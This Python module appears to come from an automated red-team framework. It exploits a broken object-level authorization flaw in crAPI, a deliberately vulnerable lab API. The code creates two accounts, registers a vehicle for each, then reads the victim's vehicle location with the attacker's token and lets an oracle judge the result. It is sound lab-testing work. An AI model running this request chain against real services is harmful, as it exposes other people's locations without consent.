"""crAPI vehicle-location BOLA (Y-11, chain step 2): another account's vehicle location,
read by its vehicleId, with no ownership check.

Real path and parameters, copied from `services/red/specs/crapi-openapi.json` (never
guessed, per CLAUDE.md's "never invent" rule): `GET /identity/api/v2/vehicle/{vehicleId}/
location` (`bearerAuth`). `add_vehicle`'s `vin`/`pincode` values are the spec's own
documented example (`"vin": "0IOJO38SMVL663989"`, `"pincode": "9896"`) -- not independently
confirmed against a live crAPI instance this session, so a real run may need a genuinely
seeded VIN instead.

Same shape as Y-07's `bola.py` on Juice Shop's basket, applied to crAPI: two throwaway lab
accounts, each adds its own vehicle, each reads its own vehicle's location (ground truth for
whose data that is), then the attacker reads the victim's vehicleId. `BolaOracle` (shared
with `bola.py`) decides from the owner marker, not the status code.
"""

import json
import secrets

from red.adapters.http import HttpResult, HttpTool
from red.domains.web.token_checks import LAB_PASSWORD, LOGIN_PATH, SIGNUP_PATH
from red.lab import CRAPI
from red.verify.export_gate import keep
from red.verify.oracle import Candidate, Proof, Verdict, VerifiedFinding
from red.verify.oracles.bola import BolaOracle
from red.verify.oracles.oob import new_token

VEHICLES_PATH = "/identity/api/v2/vehicle/vehicles"
ADD_VEHICLE_PATH = "/identity/api/v2/vehicle/add_vehicle"
LOCATION_PATH = "/identity/api/v2/vehicle/{vehicle_id}/location"
# The spec's own documented example for add_vehicle (see module docstring).
EXAMPLE_VIN = "0IOJO38SMVL663989"
EXAMPLE_PINCODE = "9896"  # noqa: S105 - not a secret, a seeded demo pincode from the spec's example


def _signup(http: HttpTool, base_url: str, email: str) -> bool:
    result = http.request(
        "POST", base_url.rstrip("/") + SIGNUP_PATH,
        json={"email": email, "name": "lab-user", "number": _random_phone_number(), "password": LAB_PASSWORD},
    )
    return result.status in (200, 201)


def _random_phone_number() -> str:
    """crAPI requires each account's phone number to be unique."""
    return str(secrets.randbelow(9_000_000_000) + 1_000_000_000)


def _login(http: HttpTool, base_url: str, email: str) -> str | None:
    result = http.request(
        "POST", base_url.rstrip("/") + LOGIN_PATH, json={"email": email, "password": LAB_PASSWORD},
    )
    if result.status != 200:
        return None
    try:
        token = json.loads(result.text)["token"]
    except (ValueError, KeyError, TypeError):
        return None
    return token if isinstance(token, str) and token else None


def _add_vehicle(http: HttpTool, base_url: str, bearer: str) -> bool:
    result = http.request(
        "POST", base_url.rstrip("/") + ADD_VEHICLE_PATH, headers={"Authorization": f"Bearer {bearer}"},
        json={"vin": EXAMPLE_VIN, "pincode": EXAMPLE_PINCODE},
    )
    return result.status == 200


def _own_vehicle_id(http: HttpTool, base_url: str, bearer: str) -> str | None:
    result = http.request("GET", base_url.rstrip("/") + VEHICLES_PATH, headers={"Authorization": f"Bearer {bearer}"})
    if result.status != 200:
        return None
    try:
        vehicles = json.loads(result.text)
    except ValueError:
        return None
    if not isinstance(vehicles, list) or not vehicles:
        return None
    vehicle_id = vehicles[0].get("uuid") if isinstance(vehicles[0], dict) else None
    return vehicle_id if isinstance(vehicle_id, str) and vehicle_id else None


def _location(http: HttpTool, base_url: str, bearer: str, vehicle_id: str) -> HttpResult:
    path = LOCATION_PATH.format(vehicle_id=vehicle_id)
    return http.request("GET", base_url.rstrip("/") + path, headers={"Authorization": f"Bearer {bearer}"})


def _owner_car_id(result: HttpResult) -> str | None:
    """`carId` in the location response is the vehicle's own id -- the owner marker here."""
    try:
        car_id = json.loads(result.text)["carId"]
    except (ValueError, KeyError, TypeError):
        return None
    return car_id if isinstance(car_id, str) else None


def _candidate(base_url: str) -> Candidate:
    return Candidate(
        domain="business_logic",
        title="BOLA: another user's vehicle location is readable by vehicleId",
        cwe_id="CWE-639",
        stride_category="Elevation of Privilege",
        mitre_technique_id="T1190",
        target=base_url.rstrip("/") + LOCATION_PATH,
        severity="high",
    )


def run(
    http: HttpTool, *, base_url: str = CRAPI,
    attacker_email: str | None = None, victim_email: str | None = None,
) -> VerifiedFinding | None:
    """Live attempt against a target. Returns a finding only if the oracle verifies it."""
    base = base_url.rstrip("/")
    candidate = _candidate(base)
    attacker_email = attacker_email or f"vbola-a-{new_token()}@horusmart.lab"
    victim_email = victim_email or f"vbola-v-{new_token()}@horusmart.lab"

    def inconclusive(reason: str) -> VerifiedFinding | None:
        proof = Proof(BolaOracle.name, "two accounts, each with its own vehicle", reason)
        return keep(candidate, Verdict.INCONCLUSIVE, proof)

    _signup(http, base, attacker_email)
    attacker_token = _login(http, base, attacker_email)
    if attacker_token is None:
        return inconclusive(f"login failed for {attacker_email}")
    if not _add_vehicle(http, base, attacker_token):
        return inconclusive("attacker's add_vehicle failed (seeded VIN/pincode may not match this instance)")
    attacker_vehicle_id = _own_vehicle_id(http, base, attacker_token)
    if attacker_vehicle_id is None:
        return inconclusive("could not read back the attacker's own vehicle id")

    _signup(http, base, victim_email)
    victim_token = _login(http, base, victim_email)
    if victim_token is None:
        return inconclusive(f"login failed for {victim_email}")
    if not _add_vehicle(http, base, victim_token):
        return inconclusive("victim's add_vehicle failed (seeded VIN/pincode may not match this instance)")
    victim_vehicle_id = _own_vehicle_id(http, base, victim_token)
    if victim_vehicle_id is None:
        return inconclusive("could not read back the victim's own vehicle id")
    if attacker_vehicle_id == victim_vehicle_id:
        return inconclusive("both accounts share one vehicle id; nothing to cross over")

    victim_own = _location(http, base, victim_token, victim_vehicle_id)
    attacker_own = _location(http, base, attacker_token, attacker_vehicle_id)
    cross = _location(http, base, attacker_token, victim_vehicle_id)

    verdict, proof = BolaOracle(
        victim_own, attacker_own, cross, extract_owner=_owner_car_id,
        requests=[
            {"method": "GET", "path": LOCATION_PATH.format(vehicle_id=victim_vehicle_id),
             "note": "victim reads own vehicle location (truth)"},
            {"method": "GET", "path": LOCATION_PATH.format(vehicle_id=attacker_vehicle_id),
             "note": "attacker reads own vehicle location"},
            {"method": "GET", "path": LOCATION_PATH.format(vehicle_id=victim_vehicle_id),
             "note": "attacker reads victim's vehicle location"},
        ],
    ).judge()
    return keep(candidate, verdict, proof)
